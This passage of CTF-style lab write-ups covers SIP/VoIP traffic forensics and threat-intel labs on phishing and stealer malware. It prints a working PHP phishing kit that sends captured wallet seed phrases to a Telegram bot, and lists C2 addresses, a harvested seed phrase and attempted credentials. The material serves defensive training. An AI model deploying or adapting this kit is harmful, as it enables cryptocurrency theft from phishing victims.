**Q4. How many UDP packets were sent from 192.168.1.26 to 24.39.217.246?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796310212615-87875d.png)

`Answer: 10`

**Q5. What is the MAC address of the system under investigation in the PCAP file?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796310536200-6a1176.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796310926744-04034a.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796310546562-d33001.png)

It is apparent that the system under investigation is

- `192.168.1.26` (IPv4)
- `fe80::b011:ed39:8665:3b0a` (IPv6)
- `c8:09:a8:57:47:93` (Ethernet/MAC address)

`Answer: c8:09:a8:57:47:93`

**Q6. What was the camera model name used to take picture 20210429_152157.jpg?**

Filter for the picture in the question

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796312295819-774a12.png)

Note that the two frames are pretty far away. And upon following the later one

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796312728987-48b753.png)

Look like we are in a directory sorta thing. If you go back one stream

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796313544888-b27588.png)

This seems like the metadata about the picture. The LG Electronics LM-Q725K is indeed a South Korean (KT carrier) variant of the LG Q7+.

Another method is to export the image (via FTP) and `exiftool` to read the metadata.

`Answer: LM-Q725K`

**Q7. What is the ephemeral public key provided by the server during the TLS handshake in the session with the session ID: `da4a0000342e4b73459d7360b4bea971cc303ac18d29b99067e46d16cc07f4ff`?**

First, apply the filter `tls.handshake.session_id == da4a0000342e4b73459d7360b4bea971cc303ac18d29b99067e46d16cc07f4ff`. Of course, we only get one result, a `TLSv1.2` request. 

The `Information` column includes `Server Hello`, `Certificate`, `Certificate Status`, `Server Key Exchange`, and `Server Hello Done`. The question asks us to focus on the public key during the TLS handshake, which resides in the `Server Key Exchange` section.

> In a TLS handshake, the pubkey in the Server Key Exchange message is a temporary (ephemeral) public key generated dynamically for that single session. It is used to calculate a shared secret between the client and server, and it is completely separate from the static public key inside the server's SSL/TLS certificate.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796314933170-77cdb5.png)

`Answer: 04edcc123af7b13e90ce101a31c2f996f471a7c8f48a1b81d765085f548059a550f3f4f62ca1f0e8f74d727053074a37bceb2cbdc7ce2a8994dcd76dd6834eefc5438c3b6da929321f3a1366bd14c877cc83e5d0731b7f80a6b80916efd4a23a4d`

**Q8. What is the first TLS 1.3 client random that was used to establish a connection with `protonmail.com`?**

Let's filter for the keyword first.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796318081320-ade2f6.png)

> A more detailed way is `tls.handshake.extensions_server_name == "protonmail.com"` and `tls.record.content_type == 22` (isolate TLS Handshake records), although `frame contains "protonmail.com"` is kinda good enough in this case (i gonna just ignore the "mail" prefix).

The question asks us to inspect the first connection, so let's just navigate to the first result (still ignoring the extra prefix).

> A client random is a 32-byte sequence of random data generated by a client and sent to the server during the initial `Client Hello` message of a TLS/SSL handshake.

Focus on `Handshake Protocol: Client Hello` > `Random`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796352837852-69322c.png)

`Answer: 24e92513b97a0348f733d16996929a79be21b0b1400cd7e2862a732ce7775b70`

**Q9. Which country is the manufacturer of the FTP server’s MAC address registered in?**

Filtering for the FTP traffic:

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796355574723-9bd3a5.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796355593783-bc10a6.png)

It is apparent that the FTP server is `PCSSystemtec_a6:1f:86` with the MAC address `08:00:27:a6:1f:86`

That address belongs to the US upon conducting a lookup.

`Answer: United States`

**Q10. What time was a non-standard folder created on the FTP server on the 20th of April?**

Follow the FTP stream, we can see that there is an abnormal folder `ftp` which was created on `Apr 20 17:53`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796356162474-f41367.png)

`Answer: 17:53`

**Q11. What URL was visited by the user and connected to the IP address `104.21.89.171`?**

With some simple filtering we can determine the answer.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796356283852-c4c3df.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796356309123-3f3ad3.png)

`Answer: http://dfir.science/`

# 1.13. Acoustic
- **Date**: Nov 30, 2026
- **Category**: Network Forensics

The challenge provides us with a packet capture `VoIP-trace.pcap` and a `log.txt` about the SIP traffic.

> **SIP traffic log (or SIP trace)** is an audit trail or textual recording of messages exchanged using the Session Initiation Protocol (SIP) to set up, modify, and tear down real-time communication sessions like VoIP voice and video calls.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796287848232-3b7185.png)

**Q1. What is the transport protocol being used?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796105311697-bf2e04.png)

> SIP is designed to be independent of the underlying transport layer protocol and can be used with the User Datagram Protocol (UDP), the Transmission Control Protocol (TCP), and the Stream Control Transmission Protocol (SCTP).

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796020468603-c3e8ad.png)

> `SIP/2.0/UDP` given in the log is a protocol identifier and transport specification, which can normally be found in `Via`, `Record-Route`, and `Route` headers of the Session Initiation Protocol (SIP).
>
> The provided identifiers indicates that the SIP signaling message uses
> - SIP version 2.0
> - carried over the User Datagram Protocol (UDP)

Moreover:

> **Voice over IP (VoIP)** primarily uses the **User Datagram Protocol (UDP)** instead of **Transmission Control Protocol (TCP)** because real-time voice communication prioritizes speed and low latency over guaranteed data delivery.

The difference between `TCP` and `UDP`:

> **TCP (Transmission Control Protocol)** is a connection-oriented protocol that guarantees reliable, ordered data delivery, while **UDP (User Datagram Protocol)** is a connectionless protocol that prioritizes speed and low latency over guaranteed delivery.

**Q2. The attacker used a bunch of scanning tools that belong to the same suite. Provide the name of the suite.**

You could see that in the log, in the `User-Agent` header of each message is the pretty abnormal `friendly-scanner`

> A `User-Agent` is a header that tells you what software a program claims to be using, such as a browser, a softphone, or a SIP server. The value is self-reported, so treat it as a clue about the software.

> `friendly-scanner` is a default `User-Agent` string used by `SIPVicious`, an open-source suite of security and auditing tools designed to scan, enumerate, and test Voice over IP (VoIP) and SIP-based PBX (Private Branch Exchange) systems.

`Answer: SIPVicious`

**Q3. What is the User-Agent of the victim system?**

Let's investigate the SIP stream.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796021942623-938c99.png)

There are two things that is very helpful to know:
- The victim is `172.25.105.40`, the host answering the scanner.
- The server's `200 OK` reply carries its own User-Agent header.

And you may have realized that `SIP` bears some resemblances to `HTTP`. That is indeed true, and this correlation can be used to infer more.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796091914909-55d488.png)

> A `200 OK` is an HTTP status code meaning the web server successfully received, understood, and processed a request.
>
> The `User-Agent` header is an HTTP request header that lets a client (like a web browser, mobile app, or bot) identify its software, version, operating system, and device type to a web server.
>
> Therefore, the `User-Agent` header from the `200 OK` represents the victim's system metadata.

That said, let's follow the "200 OK" response from the victim system.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796022994348-550a51.png)

The red one's is the client (attacker), the blue being the server's (victim).

`Answer: Asterisk PBX 1.6.0.10-FONCORE-r40`

**Q4. Which tool was only used against the following extensions: 100,101,102,103, and 111?**

Looking up for the tools in the SIPVicious suite, I stumbled upon this [repository](https://github.com/br484/sipvicious-python3) on Github.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796097339891-f014a0.png)

The suite contains a total of 5 tools tailoring with their own descriptions. Out of the five descriptions, `svcrack` seems to be the most befitting, since the rest are scanning tool `svmap` and `svwar`, server-crasher `svcrash`, and report tool `svreport`, all of which may apply to all extensions. Only `svcrack` the password cracker targetting specific endpoints. (There are also traces of brute forcing in the `pcap`)

`Answer: svcrack.py`

**Q5. Which extension on the honeypot does NOT require authentication?**

Filtering for the header `Authorization` in the log

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796115742755-2b5cff.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796115791192-4f1976.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796115803081-977f03.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796115775353-1d4566.png)

All of the extensions require authentication, except for `100` which is absent from the filter.

`Answer: 100`

**Q6. How many extensions were scanned in total?**

> `SIP REGISTER` lets a phone tell a VoIP server where to reach it. The server that handles registrations is called a registrar, and a PBX (Private Brand Exchange) such as Asterisk can fill that role.
>
> `SIP REGISTER` enumeration is when someone tries many account names or extensions to figure out which ones a VoIP server recognizes.

The log shows that the attacker has used enumeration tool, one at a time with the request `REGISTER sip:...`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796118118054-32a0d4.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796118231322-2d7916.png)

Each attempts to enumerate on the extensions come in many sizes and shapes. They can come in as a number or as a word. 

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796117941943-77856b.png)

And then there are also many enumerations without extensions.

Upon analysing the structure of each request, we can see that: each request that contains an extension is in the form of `REGISTER sip:...@...`, and those without contains no `@`

Having known the detailed format of a request, we can count the number of requests that contains an extension with this bash script. 

`grep -Ec 'REGISTER[[:blank:]]sip:[^@[:space:]]+@' log.txt`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796117907133-9e4ca9.png)

`Answer: 2652`

**Q7. There is a trace for a real SIP client. What is the corresponding user-agent? (two words, once space in between)**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796284988333-12be57.png)

Towards the end of the log, the User-Agent header is no longer "friendly-scanner" but rather "Zoiper rev.6751". This indicates the presence of a real SIP client, and this User-Agent can also be seen in the packet capture.

`Answer: Zoiper rev.6751`

**Q8. Multiple real-world phone numbers were dialed. What was the most recent 11-digit number dialed from extension 101?**

After some recon, I found that there are some requests that contain a string resembles a phone number, for example

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796286891518-d4ae0e.png)

There are some details we can infer in order to effectively pin down the correct answer:
- The question ask for the most recent one, so we will search for the lowermost request
- The question ask about the endpoint "from extension 101", we simply filter for `From: "Unknown"<sip:101` (which is a pretty constant filtering variable that is befitting with the quest)

This is the last request with a phone number I found from the extension 101.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796286527299-d6c4a2.png)

Another searching method is, again, to utilize bash script.

`grep -Ei 'From: "Unknown"<sip:101' log.txt -B8 | grep INVITE`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796287608391-fce4c9.png)

**Q9. What are the default credentials used in the attempted basic authentication? (format is username:password)**

I'm gonna inspect the HTTP stream for this question.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796288464947-20f983.png)

And there is indeed an `Authorization` Header at stream 4, encoded in Base64. Decode it and we get the attempted credentials.

`Answer: maint:password`

**Q10. Which codec does the RTP stream use? (3 words, 2 spaces in between)**

> **An audio codec** is a device or computer program that compresses and decompresses digital audio data. The term stands for coder-decoder.

Let's filter for the RTP traffic.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796288767531-92891b.png)

Take a closer look at the RTP Info column.
> - PT means Payload Type.
> - RTP carries the audio, and its header contains a number that tells the receiver how to decode it.
> - For these packets, that number is 0, illustrated in the picture below.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796290351461-2e80ec.png)

> The RTP audio/video profile assigns Payload Type 0 to PCMU, the μ-law version of the G.711 audio codec. Wireshark simply translates the number into the name you see.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796290592951-9c99b2.png)

`Answer: ITU-T G.711 PCMU`

- **Note: [RTP Q&A References](https://www.cs.columbia.edu/~hgs/rtp/faq.html)**

**Q11. How long is the sampling time (in milliseconds)?**

Researching for the codec [ITU-T G.711 PCMU](https://www.cartesia.ai/learn/g711-codec) and I stumbled upon some useful information on its stats.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796291450802-bab569.png)

One sample takes 0.125 ms, as shonw in "Codec delay". You can also glean this information upon converting the sample rate frequency (8000 Hz = 0.125 ms)

`Answer: 0.125`

**Q12. What was the password for the account with username 555?**

This time I filter for `http contains "555"` and it works wonder.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796291892752-eeabeb.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796291963550-61ddae.png)

`Answer: 1234`

**Q13. Which RTP packet header field can be used to reorder out of sync RTP packets in the correct sequence?**

With some simple researches on RTP packet header field *(with the keyword synchronization)*, we could find the answer scattering throughout the Internet, like in [this blog about RTP protocol](https://justprotocols.com/protocols/rtp).

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796292775801-f47d6d.png)

`Answer: timestamp`

**Q14. The trace includes a secret hidden message. Can you hear it?**

Navigate to Telephony > VoIP Calls > Choose the conversation and then Play Streams

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796301357711-452cbb.png)

Listen to the conversation, and at the end, the speaker said that the hidden code is "Mexico".

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1796301242684-748e58.png)

`Answer: mexico`

# 2.1. GrabThePhisher
- **Date**: Oct 30, 2026
- **Difficulty**: Easy
- **Track**: CyberDefenders - SOC Analyst Tier 1 - Level 2
- **Category**: Threat Intel

We are presented with the filesystem of a webpage.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793697271207-c171ec.png)

Go to `index.html`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793697329233-28710a.png)

*I suppose the webpage is created for the purpose of social engineering with this suspicious interface...*

**Q1. Which wallet is used for asking the seed phrase?**

I tried to click on those wallets one by one, but there are no responses, except for MetaMask, which tells me `ERR_FILE_NOT_FOUND`. However, in the filesystem, we can see the folder `metamask`, inside which contains another `index.html`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793697522218-c49d51.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793697650252-fa0932.png)

`Answer: MetaMask`

This folder also contains `metamask.php`, making the next two questions pretty much no-brainers.

```php
<?php

$request = file_get_contents("http://api.sypexgeo.net/json/".$_SERVER['REMOTE_ADDR']); 
$array = json_decode($request);
$geo = $array->country->name_en;
$city = $array->city->name_en;
$date = date("m.d.Y"); //aaja


/*
 With love and respect to all the hustler out there,
 This is a small gift to my brothers,
 All the best with your luck,
 
 Regards, 
 j1j1b1s@m3r0
*/

    $message = "<b>Welcome 2 The Jungle </b> 
    
<b>Wallet:</b> Metamask
<b>Phrase:</b> <code>" . $_POST["data"] . "</code>
<b>IP:</b> " .$_SERVER['REMOTE_ADDR'] . " | " .$geo. " | " .$city. "
<b>User:</b> " . $_SERVER['HTTP_USER_AGENT'] . "";

sendTel($message);  
	
    function sendTel($message){
		$id = "5442785564"; 
        $token = "54574*****:*******************************vxm10"; 
		$filename = "https://api.telegram.org/bot".$token."/sendMessage?chat_id=".$id."&text=".urlencode($message)."&parse_mode=html";
		file_get_contents($filename);
        $_POST["import-account__secret-phrase"]. $text = $_POST['data']."\n";;
        @file_put_contents($_SERVER['DOCUMENT_ROOT'].'/log/'.'log.txt', $text, FILE_APPEND);	
    }
      
?>
```

**Q2. What is the file name that has the code for the phishing kit?**

`Answer: metamask.php`

**Q3. In which language was the kit written?**

`Answer: PHP`

**Q4. What service does the kit use to retrieve the victim's machine information?**

Upon inspecting the PHP code:

```php
$request = file_get_contents("http://api.sypexgeo.net/json/".$_SERVER['REMOTE_ADDR']); 
$array = json_decode($request);
$geo = $array->country->name_en;
$city = $array->city->name_en;
$date = date("m.d.Y"); //aaja
```

I know nothing of `Sypex Geo`, but:

- `http://api...` resembles some kind of services
- There is `$request`, and `$array`, `$geo`, `$city`, `$date`, all of which seems to extract sensitive geographical information.
- The `geo` in `sypexgeo` may stand for `geography`.

> Sypex Geo is a high-speed, lightweight tool used to identify a visitor's country, region, city, and geographic coordinates from an IP address

`Answer: Sypex Geo`

**Q5. How many seed phrases were already collected?**

```php
file_get_contents($filename);
$_POST["import-account__secret-phrase"]. $text = $_POST['data']."\n";;
@file_put_contents($_SERVER['DOCUMENT_ROOT'].'/log/'.'log.txt', $text, FILE_APPEND);
```
I suppose the phrases are stored in `/log/log.txt`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1793698914298-02a847.png)

`Answer: 3`

**Q6. Could you please provide the seed phrase associated with the most recent phishing incident?**

`Answer: father also recycle embody balance concert mechanic believe owner pair muffin hockey`

**Q7. Which medium was used for credential dumping?**

```php
$filename = "https://api.telegram.org/bot".$token."/sendMessage?chat_id=".$id."&text=".urlencode($message)."&parse_mode=html";
```

`Answer: Telegram`

**Q8. What is the token for accessing the channel?**

```php
$token = "54574*****:*******************************vxm10";
```

`Answer: 54574*****:*******************************vxm10`

**Q9. What is the Chat ID for the phisher's channel?**

```php
$id = "5442785564";
```

`Answer: 5442785564`

**Q10. What are the allies of the phish kit developer?**

We can see their names in the comment/message.

`Answer: j1j1b1s@m3r0`

# 2.2. Yellow RAT
- **Date**: Oct 30, 2026
- **Difficulty**: Easy
- **Track**: CyberDefenders - SOC Analyst Tier 1 - Level 2
- **Category**: Threat Intel

We are presented with a malware hash `30E527E45F50D2BA82865C5679A6FA998EE0A1755361AB01673950810D071C85`, and we are prompted to gather intel on this malware using online platforms.

**Q1. What name does Red Canary use for the threat cluster associated with the SHA256 in hash.txt? Submit the name used in its technical analysis, without adding a malware-type suffix.**

> In digital forensics, a threat cluster is a group of suspicious activities or incidents that investigators link through shared evidence. That evidence might include malware, attacker controlled servers, commands, or methods used to gain access. Analysts use the cluster to track a pattern while they investigate who is responsible.

With some researches, I stumbled upon this [blog](https://www.zscaler.com/blogs/product-insights/yellow-cockatoo) about the given hash, which reveals that the threat cluster is **Yellow Cockatoo**.

`Answer: Yellow Cockatoo`

**Q2. As part of our incident response, knowing the malware's common filenames can help us scan other workstations for potential infection. What is the common filename associated with this malware? (Use VirusTotal)**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794191943096-7d0c0c.png)

The common filename associated with the malware is shown as above.

`Answer: 111bc461-1ca8-43c6-97ed-911e0e69fdf8.dll`

**Q3. Determining a malware sample's compilation timestamp can reveal insights into its development and deployment timeline. What compilation timestamp does VirusTotal show for this malware sample?**

*Details > History > Creation Time*

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794192034936-f913d4.png)

`Answer: 2020-09-24 18:26`

**Q4. Understanding when the broader cybersecurity community first identified the malware could help determine how long the malware might have been in the environment before detection. When was the malware first submitted to VirusTotal?**

*Details > History > First Submission*

`Answer: 2020-10-15 02:47`

**Q5. To completely eradicate the threat from Industries' systems, we need to identify all components dropped by the malware. What is the name of the .dat file that the malware dropped in the AppData folder?**

To fully understand how the malware really works, see more in the aforementioned [blog](https://www.zscaler.com/blogs/product-insights/yellow-cockatoo).

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794192415554-c58b23.png)

`Answer: solarmarker.dat`

**Q6. It is crucial to identify the C2 servers with which the malware communicates to block its communication and prevent further data exfiltration. What is the C2 server that the malware is communicating with?**

Again, read the above documentation:

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794195762789-b5f95c.png)

You can also find the server in VirusTotal (*Behavior > Activity Summary*)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794195643873-820a61.png)

`Answer: https://gogohid.com`

# 2.3. IcedID
- **Date**: Oct 30, 2026
- **Difficulty**: Easy
- **Track**: CyberDefenders - SOC Analyst Tier 1 - Level 2
- **Category**: Threat Intel

We are presented with a malware hash `191eda0c539d284b29efe556abb05cd75a9077a0`, and we are prompted to gather intel on this malware using online platforms.

**Q1. What is the name of the file associated with the given hash?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794198219949-c57506.png)

`Answer: document-1982481273.xlsm`

**Q2. Can you identify the filename of the GIF file that was deployed?**

*Relations > Connected URLs*

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794199472749-092fe3.png)

`Answer: 3003.gif`

**Q3. How many domains does the malware look to download the additional payload file in Q2?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794200473506-781be1.png)

`Answer: 5`

**Q4. From the domains mentioned in Q3, a DNS registrar was predominantly used by the threat actor to host their harmful content, enabling the malware's functionality. Can you specify the Registrar INC of the domain that end with .com?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794200453116-59f1b0.png)

From **Q2** and **Q3**, we can see that there is only one Contacted Domain overlaps with the Contacted URL that deploy the `3003.gif`, which is `tajushariya.com`. Its registrar is `NameCheap, Inc.`

`Answer: NAMECHEAP`

**Q5. Could you specify the threat actor linked to the sample provided?**

According to this page [malpedia](https://malpedia.caad.fkie.fraunhofer.de/details/win.icedid), the threat actor behind IcedID is `GOLD CABIN`

`Answer: GOLD CABIN`

**Q6. In the Execution phase, what function does the malware employ to fetch extra payloads onto the system?**

The malware is distributed on Microsoft Excel, Windows. On Windows, `URLDownloadToFile` is a common function for downloading an additional file onto the system. Here we need the ANSI version of it, `URLDownloadToFileA`. The A in the function means it expects those strings for the URL and file path.

> Reference:
> - https://www.fortinet.com/blog/threat-research/icedid-malware-analysis-part-two
> - https://learn.microsoft.com/en-us/previous-versions/windows/internet-explorer/ie-developer/platform-apis/ms775123(v=vs.85)

`Answer: URLDownloadToFileA`

# 2.4. Red Stealer
- **Date**: Nov 10, 2026
- **Difficulty**: Easy
- **Track**: CyberDefenders - SOC Analyst Tier 1 - Level 3
- **Category**: Threat Intel

We are presented with a malware hash `248FCC901AFF4E4B4C48C91E4D78A939BF681C9A1BC24ADDC3551B32768F907B`, and we are prompted to gather intel on this malware using online platforms.

**Q1. Categorizing malware enables a quicker and clearer understanding of its unique behaviors and attack vectors. What category has Microsoft identified for that malware in VirusTotal?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794396882695-2b3cc7.png)

With Microsoft's threat naming convention and categorization, Trojan should be the correct answer here.

`Answer: Trojan`

**Q2. Clearly identifying the name of the malware file improves communication among the SOC team. What is the file name associated with this malware? Note: Don't include the file extension in the name.**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794397061680-8269e5.png)

`Answer: Wextract`

**Q3. Knowing the exact timestamp of when the malware was first observed can help prioritize response actions. Newly detected malware may require urgent containment and eradication compared to older, well-documented threats. What is the UTC timestamp of the malware's first submission to VirusTotal?**

*Details > History > First Submission*

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794397386975-85f053.png)

`Answer: 2023-10-06 04:41`

**Q4. Understanding the techniques used by malware helps in strategic security planning. What is the MITRE ATT&CK technique ID for the malware collecting data from the local system prior to exfiltration?**

Researching with such keywords from the question, I stumbled upon [MITRE ATT&CK technique ID T1005, Data from Local System](https://attack.mitre.org/techniques/T1005/)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794397252708-ff5208.png)

`Answer: T1005`

**Q5. Following execution, the malware performs a connectivity check by resolving a well-known social-media domain before contacting its C2. Which single domain does it resolve for this check?**

There are multiple traces of `facebook.com` in *Relations > Contacted URLs & Contacted Domains*

`Answer: facebook.com`

**Q6. Once the malicious IP addresses are identified, network security devices such as firewalls can be configured to block traffic to and from these addresses. Can you provide the IP address and destination port the malware communicates with?**

*Behavior > Network Communication > IP Traffic & Memory Pattern URLs/IPs*

`Answer: 77.91.124.55:19071`

**Q7. YARA rules are designed to identify specific malware patterns and behaviors. Using MalwareBazaar, what's the name of the YARA rule created by "Varp0s" that detects the identified malware?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794404797829-207597.png)

> **YARA** allows analysts to create custom descriptions, known as **YARA** rules, that capture the "DNA" of malware families. These rules combine textual strings, hexadecimal sequences, and regular expressions with Boolean logic. Instead of relying strictly on fragile file hashes (which change if a single byte is altered), **YARA** scans files, memory processes, or directories for specific code fragments, configurations, or behavioral patterns.


Go to *MalwareBazaar > Browse* with the search syntax `sha256:248fcc901aff4e4b4c48c91e4d78a939bf681c9a1bc24addc3551b32768f907b`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794404462724-c0558c.png)

*Click on the only result found*

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794404624727-5e984c.png)

*Go to YARA*

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794404669377-2f9a1b.png)

`Answer: detect_Redline_Stealer`

**Q8. Understanding which malware families are targeting the organization helps in strategic security planning for the future and prioritizing resources based on the threat. Can you provide the different malware alias associated with the malicious IP address according to Malpedia?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794404976274-3f674c.png)

`Answer: RECORDSTEALER`

**Q9. By identifying the malware's imported DLLs, we can configure security tools to monitor for the loading or unusual usage of these specific DLLs. Can you provide the DLL utilized by the malware for privilege escalation?**

*Details > Portable Executable Info > Imports*

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794405053688-7cf042.png)

Click on each imported DLLs to inspect them further.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794405097986-ce4456.png)

`ADVAPI32.dll` is seemingly used for privilege escalation, the others are irrelevant.

> Reference: https://learn.microsoft.com/en-us/troubleshoot/windows-client/setup-upgrade-and-drivers/dynamic-link-library

`Answer: ADVAPI32.dll`

# 2.5. Oski
- **Date**: Nov 10, 2026
- **Difficulty**: CyberDefenders - SOC Analyst Tier 1 - Level 3
- **Category**: Threat Intel

We are presented with a malware hash `12c1842c3ccafe7408c23ebf292ee3d9`, and we are prompted to gather intel on this malware using online platforms.

**Q1. Determining the creation time of the malware can provide insights into its origin. What was the time of malware creation?**

*Details > History > Creation Time*

`Answer: 2022-09-28 17:40`

**Q2. Identifying the command and control (C2) server that the malware communicates with can help trace back to the attacker. Which C2 server does the malware in the PPT file communicate with?**

From *Relations > Contacted URLs | Behavior > Network Communication*, the C2 server that the malware commmunicates seems to be `http://171.22.28.221/5c06c05b7b34e8e6.php`.

`Answer: http://171.22.28.221/5c06c05b7b34e8e6.php`

**Q3. Identifying the initial actions of the malware post-infection can provide insights into its primary objectives. What is the first library that the malware requests post-infection?**

From *Relations > Contacted URLs | Behavior > Network Communication*, the (first) library the malware requests is `sqlite3.dll`.

`Answer: sqlite3.dll`

**Q4. By examining the provided [Recorded Future Triage](https://tria.ge/260730-engzhayhja) report, what RC4 key is used by the malware to decrypt its base64-encoded string?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794409914324-342eef.png)

`Answer: 5329514621441247975720749009`

**Q5. By examining the MITRE ATT&CK techniques displayed in the [Any.run sandbox report](https://app.any.run/tasks/d55e2294-5377-4a45-b393-f5a8b20f7d44), identify the main MITRE technique (not sub-techniques) the malware uses to steal the user’s password.**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794410067830-6b679f.png)

`Answer: T1555`

**Q6. By examining the child processes displayed in the [Any.run sandbox report](https://app.any.run/tasks/d55e2294-5377-4a45-b393-f5a8b20f7d44), which directory does the malware target for the deletion of all DLL files?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794410163073-354776.png)

In `cmd.exe`, `del "C:\ProgramData\*.dll"` used the wildcard `*` to apply the deletion to all files in the folder `"C:\ProgramData\*.dll"`

`Answer: C:\ProgramData`

**Q7. Understanding the malware's behavior post-data exfiltration can give insights into its evasion techniques. By analyzing the child processes, after successfully exfiltrating the user's data, how many seconds does it take for the malware to self-delete?**

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794410315458-b5bb4e.png)

There is a 5-second timeout in the deletion.

`Answer: 5`

# 2.6. 3CX Supply Chain
- **Date**: Nov 12, 2026
- **Difficulty**: Easy
- **Track**: CyberDefenders - SOC Analyst Tier 1 - Level 4
- **Category**: Threat Intel

We are presented with a Windows Installer package `.msi`

> MSI file is a standard database file used by Microsoft Windows to install, maintain, update, and remove software.

**Q1. Understanding the scope of the attack and identifying which versions exhibit malicious behavior is crucial for making informed decisions if these compromised versions are present in the organization. How many versions of 3CX running on Windows have been flagged as malware?**

The question prompts us to investigate public threat intelligence reports on the 3CX compromise via cybersecurity vendors, such as `Zscaler`, `Unit42`, `Mandiant`, `CrowdStrik`, or `SentinelOne`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794468566913-f19c8c.png)

There are two affected versions running on Windows.

`Answer: 2`

**Q2. Determining the age of the malware can help assess the extent of the compromise and track the evolution of malware families and variants. What's the UTC creation time of the .msi malware?**

Upload the file onto VirusTotal and start inspecting.

`Answer: 2023-03-13 06:33`

**Q3. Executable files (.exe) are frequently used as primary or secondary malware payloads, while dynamic link libraries (.dll) often load malicious code or enhance malware functionality. Analyzing files deposited by the Microsoft Software Installer (.msi) is crucial for identifying malicious files and investigating their full potential. Which malicious DLLs were dropped by the .msi file?**

There is a handful amount of `.dll` files upon inspecting `Files Dropped`

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794469051180-20a96f.png)

Which of them is the malicious one, you may ask? We can inspect them further by taking their SHA256 to view it again on the very VirusTotal

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794469175340-703e20.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794469331095-bcfaf4.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794469301486-462f58.png)

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794469349581-f91132.png)

As we can see,only the two files `ffmpeg.dll` and `d3dcompiler_47.dll` are marked as malicious (as trojans, to be precise), while the others are not harmful.

`Answer: ffmpeg.dll,d3dcompiler_47.dll`

**Q4. Recognizing the persistence techniques used in this incident is essential for current mitigation strategies and future defense improvements. What is the MITRE Technique ID employed by the .msi files to load the malicious DLL?**

Search for the `3CX Supply Chain Attack` campaign.

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794472386279-263519.png)

Reading further, there is a technique with a befitting description:

![image](/images/posts/cyberdefenders-lab-2f7e08/image-1794474081905-f8c1f2.png)

`Answer: T1574`

**Q5. Recognizing the malware type (threat category) is essential to your investigation, as it can offer valuable insight into the possible malicious actions you'll be examining. What is the threat category of the two malicious DLLs?**

`Answer: Trojan`

